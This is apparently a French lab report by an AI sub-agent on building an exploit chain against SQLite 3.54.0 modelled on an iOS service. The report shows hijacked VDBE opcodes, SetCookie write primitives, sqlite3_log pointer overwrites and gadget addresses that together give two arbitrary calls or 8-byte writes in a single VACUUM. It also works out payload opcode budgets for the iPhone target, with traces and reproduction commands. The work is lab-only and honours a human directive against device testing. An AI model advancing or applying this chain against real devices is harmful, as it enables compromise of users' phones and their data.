# chain2-lab — deux appels enchaînés dans un seul VACUUM : `sqlite3_log` ×2 → 2 appels `fn(arg)` / `F(arg0,arg1)`

Sous-agent « chain2-lab », 2026-12-26. Périmètre : `Nobreak/agents/chain2-lab/` et scratch
`/tmp/chain2-lab/`. **Laboratoire Linux x86_64 uniquement** (directive humaine `COM.md`
`d367d03` : aucun test iPhone, aucune consigne de test). Binaire `-no-pie`, sans PAC, SQLite
3.54.0, modèle XZone simulé. Aucun autre fichier du dépôt modifié, aucun commit/push.

**Statut** : la remarque de `agents/gen-apple-nums` §5 (« `Halt p2=2` produit DEUX
`sqlite3_log` ») est exploitée et mesurée : dans **un seul `VACUUM main INTO` READONLY**, le
premier appel réécrit `pLogArg`, le second `sqlite3_log` part donc sur une **autre** structure →
**deuxième appel** (cible différente, ou deuxième écriture 8 o). 4 variantes + 2 contrôles +
matrice 30 runs + 12 runs répétés par variante : **tout passe (`run_all.sh` exit 0)**.

---

## 0. Résumé

| # | Question | Résultat | Statut |
| --- | --- | --- | --- |
| 1 | Combien de `sqlite3_log` un seul VACUUM peut-il produire (labo) ? | **Au plus 2** (matrice 30 runs : `Halt p1` ∈ {1,5,11,19,26} × `p2` ∈ {0..5}) : **2 logs seulement pour `p2=2` (OE_Abort) et `p2=3` (OE_Fail)** ; 1 log pour `p2` = 0,1,4,5. Le 1er log vient de `OP_Halt` (`statement aborts at <pc>: ; []`), le 2e du Vdbe extérieur (déclencheur) qui touche la page abîmée (`statement aborts at 192: … ; [/* TRIGGER tr */ INSERT INTO vacuum_…`). `rc` du 2e log = `p1` (observé : 5→5, 11→11, 19→19, 26→26 ; 1→267). | **Mesuré** (`out` : `logs/matrix.txt`) |
| 2 | **Route A** (gadget `G`, 2e appel sur une cible signed différente) | **OUI** : `xLog = S(G)`; 1er log → `G(T)` → `fn1 = T(unixClose)` avec `x0 = A0` → `F = write-8` (`src, &pLogArg`) → **`pLogArg := T2`** (`[T2+0x18]=S(fn2)`, `[T2+0x20]=arg2`) ; 2e log → `G(T2)` → **`fn2(arg2)`**. Trace : `NBXLOG_GADGET n=2 p=0x5383d0 fn=0000000000407999 arg=1122334455667788` → `NBCH2_TARGET2 x=0x1122334455667788 hits=1`. **12/12 runs** (arg 32 bits) et **12/12** (arg 64 bits). | **Démontré (labo)** ; 23 opcodes iOS → **hors budget** de 21 (§4) |
| 3 | **Route B** (route directe `X3` : `xLog = S(T)`, sans gadget) | **OUI — et la variante directe `xlog_direct` de `blueprint-root` §3.4 est validée au labo pour la 1re fois** : `T` est appelée directement `(A0, 11, &zMsg)` et ignore `x1`/`x2` (`NBX2_UNIXCLOSE T pFile=… x1=0xb`). 1er appel : `T(A0)` → `F(write-8)(src, &pLogArg)` → **`pLogArg := A0b`** ; 2e log → `T(A0b, 11, …)` → `F(write-8)(src2, dst2)` → **2e écriture 8 o arbitraire** (`dst2 : 0x0badf00dcafe1234 → 0xcafebabe12345678`, la 1re cible reste `0xcafebabe12345678`). **12/12 runs** (valeur 32 bits, 21 slots) et **12/12** (valeur 64 bits, 22 slots). | **Démontré (labo)** ; **tient en 21 opcodes** avec valeur 32 bits (§4) |
| 4 | Contrôles : `Halt p2=0` (1 seul log) | 1 seul appel : route A → `gadget=1 unixclose=1 write8=1 target2=0` (2e cible jamais appelée) ; route B → `unixclose=1 write8=1` (2e écriture absente). Le 2e appel vient bien du **2e `sqlite3_log`**. | **Mesuré** (`Actrl`, `Bctrl`) |
| 5 | Le slot 21 du payload est-il exécutable ? | **Oui au labo** : `A64`/`B64` = 22 slots (0..21, `Halt` en slot 21), framing OK, effet OK, 12/12. Cohérent avec le code : `pOp->nExec++` n'a lieu que si `bStmtScanStatus` est vrai (3.54.0 l.97236–97244 ; dans le labo `bStmtScanStatus=0`). `blueprint-root` §1.2 reste prudent (21 slots) car `bStmtScanStatus` sur l'appareil n'est pas mesuré. | **Mesuré (labo)** ; iOS : **hypothèse** (`bStmtScanStatus==0`) |
| 6 | Budget d'opcodes iOS (montage statique, `SetCookie` 102 / `Halt` 72) | **Route B valeur 32 bits : 19 dwords + pivot + `Halt` = 21 opcodes (tient)**. Route B valeur 64 bits : 20 dwords → 22 (slot 21, §5). Route A : 21 dwords → **23 (ne tient pas ; il manque 2 opcodes)**. | **Calculé** (§4) |

**Ce que ça change** : un seul VACUUM ne fait pas qu'**un** appel ; avec `Halt p2=2` (ou 3) on
enchaîne **deux appels `F(arg0,arg1)`** à la même fonction `F` (route B) — p.ex. deux écritures
8 o, ou une écriture puis un appel — sans second VACUUM. La route A (2e cible signée différente)
est démontrée au labo mais coûte 23 opcodes : **elle ne rentre pas** dans le budget statique
actuel de 21 opcodes sans couper 2 dwords (§4.3).

---

## 1. Harnais et reproduction

`build.sh` = même chaîne de patchs que `agents/stage2lab/build.sh` (`xzone-exploit`,
`fts5-filter`, `fce5-aop`, `arb-write`, `jop-lab`, `xlog-lab/patch_xlog.py`) + `sim_chain2.c` =
`stage2lab/sim_stage2.c` + les doublures d'enchaînement :

- `nb_xlog_gadget(p, rc, zMsg)` : sosie du gadget Apple `0x19e913078` — `fn=[p+0x18]`,
  `x0=[p+0x20]`, appelle `fn(x0, 0x51, zMsg)` (`x2` = `zMsg` comme sur l'appareil) ;
- `nb_unixclose(a0, x1, x2)` : sosie de `T = unixClose 0x19e7eb618` (mêmes offsets
  `+0xa0/+0x10/+0x30/+0x18/+0x68/+0x58`, zéroïse `A0..A0+0xbf`, retour `w0=0`) ;
- `nb_write8_thunk(arg0, arg1)` : sosie de `F = 0x19e803ff8` → `*(u64*)arg1 = *(u64*)(arg0+8)` ;
- `nb_asys_munmap_slot` : slot `aSyscall.munmap` échangéable (valeur initiale = doublure qui
  logue `NBX2_MUNMAP_ORIG`) ;
- nouveaux : `nb_fake_unixfile2` (`A0b`), `nb_src2`, `nb_t2` (structure `p` pour le gadget :
  `[+0x18]`, `[+0x20]`), `nb_write_target2` (sentinelle `0x0badf00dcafe1234`),
  `nb_chain2_target2(x)` (2e cible à 1 argument, logue `NBCH2_TARGET2`).

```sh
cd Nobreak/agents/chain2-lab
WORK=/tmp/chain2-lab sh build.sh      # ~1 min (amalgame /tmp/nb-sq/sqlite-amalgamation-3540000)
sh run_all.sh                         # ~10 s : A, A64, Actrl, B, Bctrl, B64, matrice 30 runs, 12×4 répétitions
python3 exp_chain2.py A               # une variante avec traces complètes
python3 exp_chain2.py matrix          # Halt p1 × p2 → nombre de sqlite3_log
```

Adresses du binaire de labo (`sim_chain2 probe`, non-PIE, high32 = 0) :
`xlog(T)=0x533598`, `plogarg=T+8=0x5335a0`, `xtest=T+0x18=0x5335b0`, `blocal=T+0x20=0x5335b8`,
`gadget=0x407a38`, `unixclose=0x407beb`, `write8=0x4079e5`, `munmapslot=0x538598`,
`a0=0x5384d8`, `a0b=0x538408`, `src=0x5384c8`, `src2=0x5383f8`, `t2=0x5383d0`,
`target=0x533210`, `target2=0x533218`, `fn2=0x407999`.

Montage identique à `xlog-lab`/`stage2lab` : payload 901 o dans l'`aOp` du Vdbe détourné (repris
à `pc=4`), slots 0..7 = `Goto(8)`, slot 8 = pivot `SetCookie P1=2 P2=301 P3=bswap32(T−36)`, puis
un `SetCookie` par dword (`P2=(D−T)/4`, index signé 32 bits), `Halt p1=11 p2=2` (ou 0).

---

## 2. Faits mesurés (labo)

### 2.1 Matrice `Halt p1` × `p2` (`logs/matrix.txt`)

Payload « gadget simple » (`[T+0x18]=fn2`, `[T+0x20]=arg 64 bits`, `pLogArg=T`), 30 runs :

```text
p2:          0   1   2   3   4   5
p1=1  log:   1   1   2   2   1   1
p1=5  log:   1   1   2   2   1   1
p1=11 log:   1   1   2   2   1   1
p1=19 log:   1   1   2   2   1   1
p1=26 log:   1   1   2   2   1   1
```

- **2 logs ⇔ `p2` ∈ {2, 3}**, quel que soit `p1` (tous `exit=139`, 30/30). Jamais 3.
- Contenu des 2 logs (`logs/mx_11_2.err`) :
  1. `rc=11 zMsg=statement aborts at 14: ; []` (handler `OP_Halt`, `p4.z=NULL` → `""`) ;
  2. `rc=11 zMsg=statement aborts at 192: database disk image is malformed; [/* TRIGGER tr */ INSERT INTO vacuum_…` (Vdbe extérieur, `abort_due_to_error` → `sqlite3VdbeLogAbort`).
- `rc` du 2e log = `p1` (sauf `p1=1` → `267 = 0x10b`) : `p1=5` → « database is locked », `p1=19`
  → « constraint failed », `p1=26` → « file is not a database ». (Conséquence : avec `Halt
  p1=11 p2=2`, les deux logs arrivent avec `rc=11` ; le 2e `zMsg` dépend de `p1`.)

### 2.2 Route A — gadget + réécriture de `pLogArg` (`logs/A.err`, `logs/A64.err`)

Écritures (labo, 1 dword chacune car high32 = 0) : `[T+0x18]=unixclose`, `[T+0x20]=A0`,
`[T+0x08]=T`, `[A0+0x18]=0xffffffff`, `[A0+0x68]=src`, `[A0+0x58]=T+8` (dst du write-8),
`[src+8]=t2`, `[t2+0x18]=fn2`, `[t2+0x20]=arg2`, `[munmap]=write8`, `[T+0x00]=gadget` (en
dernier). 11 dwords → 21 slots ; `A64` ajoute `[t2+0x24]=arg2 haut` → 12 dwords → 22 slots.

Extrait `logs/A64.err` :

```text
NBXLOG_LOG rc=11 xLog=0x407a38 pLogArg=0x533598 …
NBXLOG_GADGET n=1 p=0x533598 rc=11 fn=0000000000407beb arg=00000000005384d8
NBX2_UNIXCLOSE T pFile=0x5384d8 x1=0x51
NBX2_CALL slot(munmap)@0x538598=0x4079e5 arg0=0x5384c8 arg1=0x5335a0
NBX2_WRITE8 F=write8 dst=0x5335a0 old=0x533598 new=0x5383d0 hits=1       <- pLogArg := T2
NBXLOG_LOG rc=11 xLog=0x407a38 pLogArg=0x5383d0 …                         <- 2e log, pLogArg=T2
NBXLOG_GADGET n=2 p=0x5383d0 rc=11 fn=0000000000407999 arg=1122334455667788
NBCH2_TARGET2 x=0x1122334455667788 hits=1
NBCH2_SUMMARY(segv) gadget=2 unixclose=1 write8=1 target2=1 target2_arg=0x1122334455667788 …
```

- `A` (arg `0x55667788`) : 12/12 runs ; `A64` (arg `0x1122334455667788`) : 12/12 runs.
- `Actrl` (`Halt p2=0`) : 1 log, `gadget=1 unixclose=1 write8=1 target2=0` → pas de 2e appel.
- Ordre : appel 1 (écriture de `pLogArg`) → retour de `T` (zéroïse `A0`) → 2e log → appel 2
  `fn2(arg2)` ; puis `SIGSEGV` (chemin d'erreur du Vdbe, comme avant).

### 2.3 Route B — directe `xLog = S(T)` (sans gadget), 2× `T→F` (`logs/B.err`, `logs/B64.err`)

Écritures : `[T+0x08]=A0`, `[A0+0x18]=0xffffffff`, `[A0+0x68]=src`, `[A0+0x58]=T+8`,
`[src+8]=A0b`, `[A0b+0x18]=0xffffffff`, `[A0b+0x68]=src2`, `[A0b+0x58]=target2`,
`[src2+8]=valeur` (1 dword ; `B64` : 2 dwords en `src2+8`/`src2+12`), `[munmap]=write8`,
`[T+0x00]=unixclose` (en dernier). `B` = 11 dwords → 21 slots ; `B64` = 12 → 22 slots.

Extrait `logs/B64.err` :

```text
NBXLOG_LOG rc=11 xLog=0x407beb pLogArg=0x5384d8 …                  <- xLog = S(T) direct
NBX2_UNIXCLOSE T pFile=0x5384d8 x1=0xb                             <- T(A0, 11, &zMsg)
NBX2_CALL slot(munmap)@0x538598=0x4079e5 arg0=0x5384c8 arg1=0x5335a0
NBX2_WRITE8 F=write8 dst=0x5335a0 old=0x5384d8 new=0x538408 hits=1 <- pLogArg := A0b
NBXLOG_LOG rc=11 xLog=0x407beb pLogArg=0x538408 …                  <- 2e log, pLogArg=A0b
NBX2_UNIXCLOSE T pFile=0x538408 x1=0xb
NBX2_CALL slot(munmap)@0x538598=0x4079e5 arg0=0x5383f8 arg1=0x533218
NBX2_WRITE8 F=write8 dst=0x533218 old=0x0badf00dcafe1234 new=0xcafebabe12345678 hits=2
NBCH2_SUMMARY(segv) gadget=0 unixclose=2 write8=2 target2=0 … target2_cell=0xcafebabe12345678 a0_zero=1 a0b_zero=1
```

- `B` (valeur `0x11223344`) : 12/12 runs ; `B64` (valeur `0xcafebabe12345678`) : 12/12 runs ;
  `Bctrl` (`p2=0`) : 1 seul appel (pas de 2e écriture).
- **`T` accepte `x1=rc` et `x2=&zMsg` sans les lire** → la variante directe `xlog_direct`
  (`blueprint-root` §3.4, jamais exécutée) est **validée au labo** (gadget inutile, `S(G)` inutile).
- Après le 1er appel, `T` a zéroïsé `A0` ; `pLogArg` ayant été réécrit vers `A0b` (zone
  distincte), le 2e appel travaille sur une structure intacte.
- Échec contrôlé : si `pLogArg` n'est pas réécrit (`Actrl`/`Bctrl`), il n'y a qu'un appel.

---

## 3. Ce que la double écriture permet (et ne permet pas)

- Route B : **deux appels `F(arg0,arg1)` puis `F(arg0b,arg1b)` à la même fonction `F`** (celle
  du slot `aSyscall.munmap` échangé). Le `write-8` sert au 1er appel (réécrire `pLogArg`) puis
  au 2e : c'est **une 2e écriture 8 o arbitraire** dans le même VACUUM (avec `B64` : 64 bits
  choisis). Le 1er appel peut aussi, au lieu de réécrire `pLogArg`, faire autre chose — mais
  alors `T` zéroïse `A0` et le 2e appel est perdu (`[A0+0x68]=0`). Pour un `F` **non-écriture**
  (syscall 2 args : `unlink`, `mkdir`, `chmod`…), il n'y a pas de moyen dans le même VACUUM de
  réécrire `pLogArg` : **un seul appel par VACUUM** pour ces `F`. (Hypothèse non testée : un `F`
  qui écrirait lui-même `pLogArg` en même temps que son effet — aucun dans l'univers 2 args.)
- Route A : 2e appel vers une **fonction signée différente** `fn2(arg2)` (1 argument arbitraire) ;
  démontrée au labo mais **23 opcodes** côté iOS (§4.3) → inutilisable en l'état dans le montage
  statique 21 opcodes.
- Pas de 3e appel : le maximum de `sqlite3_log` par VACUUM est 2 (matrice).

---

## 4. Budget iOS (montage statique, numérotation Apple : `SetCookie` 102, `Halt` 72)

Rappel (`blueprint-root` §3) : montage statique = pas de trampoline, **21 opcodes max** (slots
0..20) ; 1 opcode = pivot + 1 `SetCookie` par dword (4 o). Un pointeur/une valeur 64 bits = 2
dwords ; les octets hauts déjà nuls dans la zone scratch BSS n'ont pas besoin d'être écrits.

### 4.1 Route B (directe `xLog = S(T)`, 2 × `T→F`)

| Élément | Dwords iOS |
| --- | ---: |
| `T+0x08` `pLogArg = A0` | 2 |
| `A0+0x18 = 0xffffffff` (saute `close(fd)`, haut déjà 0) | 1 |
| `A0+0x68 = src` | 2 |
| `A0+0x58 = T+8` (&`pLogArg`) | 2 |
| `src+8 = A0b` | 2 |
| `A0b+0x18 = 0xffffffff` | 1 |
| `A0b+0x68 = src2` | 2 |
| `A0b+0x58 = dst2` | 2 |
| `src2+8 = valeur` | 1 (32 bits) / 2 (64 bits) |
| slot `munmap` = `S(F8)` | 2 |
| `T+0x00` `xLog = S(T)` (en dernier) | 2 |
| **Total SetCookie** | **19 (32 bits) / 20 (64 bits)** |
| **Opérateurs (pivot + N + `Halt`)** | **21 ✅ / 22 (slot 21 requis)** |

### 4.2 Route A (gadget, 2e cible `fn2`)

| Élément | Dwords iOS |
| --- | ---: |
| `T+0x00` `xLog = S(G)` | 2 |
| `T+0x08` `pLogArg = T` | 2 |
| `T+0x18` `fn1 = S(T)` | 2 |
| `T+0x20` `arg1 = A0` | 2 |
| `A0+0x18`, `A0+0x68=src`, `A0+0x58=T+8` | 1 + 2 + 2 |
| `src+8 = T2` | 2 |
| `T2+0x18 = S(fn2)`, `T2+0x20 = arg2` | 2 + 2 |
| slot `munmap` = `S(F8)` | 2 |
| **Total SetCookie** | **21** |
| **Opérateurs** | **23 ❌ (2 de trop)** |

### 4.3 Comment la route A pourrait tenir (hypothèses, non mesurées)

- Retirer `[A0+0x18]=0xffffffff` (1 dword : `close(0)` via `aSyscall.close`, cf. `jop-step2`
  §3.2 « survivable ») → 22 opcodes (nécessite le slot 21) ; il manque encore 1 opcode.
- Écrire `xLog := S(T)` au lieu de `pLogArg` (`F(src=slot T−8? non : write-8 copie
  `[arg0+8]` → `arg0 = slot de S(T) − 8` pour copier le pointeur signé sans le connaître)` puis
  2e appel `T(pLogArg, 11, &zMsg)` = `T(T)`, donc champs `[T+0x68]=arg0`, `[T+0x58]=arg1` à
  écrire dans la fenêtre `T+0x58/+0x68` (champs `sqlite3Config` **inconnus** hors fenêtre) → 19
  dwords (21 opcodes) mais `[T+0x18]` (lire comme `fd`) = `S(T)` → dépend du bit 31 de
  `low32(S(T))` (non mesuré) et écrit dans des champs `sqlite3Config` non cartographiés :
  **non recommandé sans vérification statique**.

### 4.4 Variante 64 bits de la route B sans le slot 21

Retirer `[A0b+0x18]` (accepte `close(0)` au 2e appel) → 19 dwords → 21 opcodes avec valeur
64 bits. À vérifier sur le code Apple (`unixClose` : `ldr w0,[x19,#0x18] ; tbnz w0,#31`) et sur
le comportement de `close(0)` dans BackupAgent2 (le labo ne simule pas `aSyscall.close`).

---

## 5. Hypothèses et limites

- **Labo x86_64 sans PAC** : `G`, `T`, `F`, le slot `munmap` et les zones scratch sont des
  doublures C aux mêmes offsets ; le mutex global (`unixBigLock`, slots `0x1edec2280/90`) et le
  `close(fd)` réel ne sont pas simulés ; `x1=0x51` passé par le gadget de labo (sur l'appareil
  `x1=&petite struct pile`), `x2=zMsg` comme sur l'appareil.
- **2e `sqlite3_log` dépend du montage** : au labo il vient du Vdbe extérieur (déclencheur) qui
  touche la page abîmée (même base `fce5` que `arb-write`/`xlog-lab`) ; sur l'appareil, le plan
  statique (`blueprint-root` §3.1) réutilise cette base — le 2e log est **attendu mais non
  mesuré** sur arm64e/appareil. S'il n'a pas lieu, seule la 1re moitié s'exécute (1 appel).
- **`bStmtScanStatus`** : le slot 21 (`A64`/`B64`) n'est sûr que si `bStmtScanStatus==0`
  (défaut) ; non mesuré dans BackupAgent2 (piste : `agents/xlog3`).
- Les écritures labo sont en **numérotation vanilla** (SQLite 3.54.0) ; sur iOS il faut la
  numérotation Apple (`SetCookie` 102, `Halt` 72, `Goto` 9) et les valeurs `S(...)` du boot.
- Aucun test téléphone (directive `d367d03`), aucun exploit arm64e écrit.

---

## 6. Fichiers livrés (`agents/chain2-lab/`)

| Fichier | Rôle |
| --- | --- |
| `RAPPORT.md` | ce rapport |
| `sim_chain2.c` | driver de labo (copie de `stage2lab/sim_stage2.c` + `A0b`/`src2`/`t2`/`nb_chain2_target2`, probe, résumés `NBCH2_SUMMARY`) |
| `build.sh` | reconstruit `/tmp/chain2-lab/sim_chain2` (même chaîne de patchs que `stage2lab`) |
| `common.py`, `gen_ff.py`, `xz_sim_brk.c` | copies de `stage2lab` (générateur de base piégée, XZone simulé) |
| `exp_chain2.py` | variantes A / A64 / Actrl / B / Bctrl / B64, matrice `p1`×`p2`, répétitions (`--repeat` via `repA`/`repB`…), vérifications + logs |
| `run_all.sh` | tout rejouer (exit 0 si tout passe) → `logs/run_all.txt` |
| `logs/` | `A*.err/.out`, `B*.err/.out`, `Actrl`, `Bctrl`, `mx_<p1>_<p2>.*`, `matrix.txt`, `run_all.txt` (les 12 répétitions par variante sont résumées dans `run_all.txt` ; leurs logs sont régénérés par `run_all.sh`) |
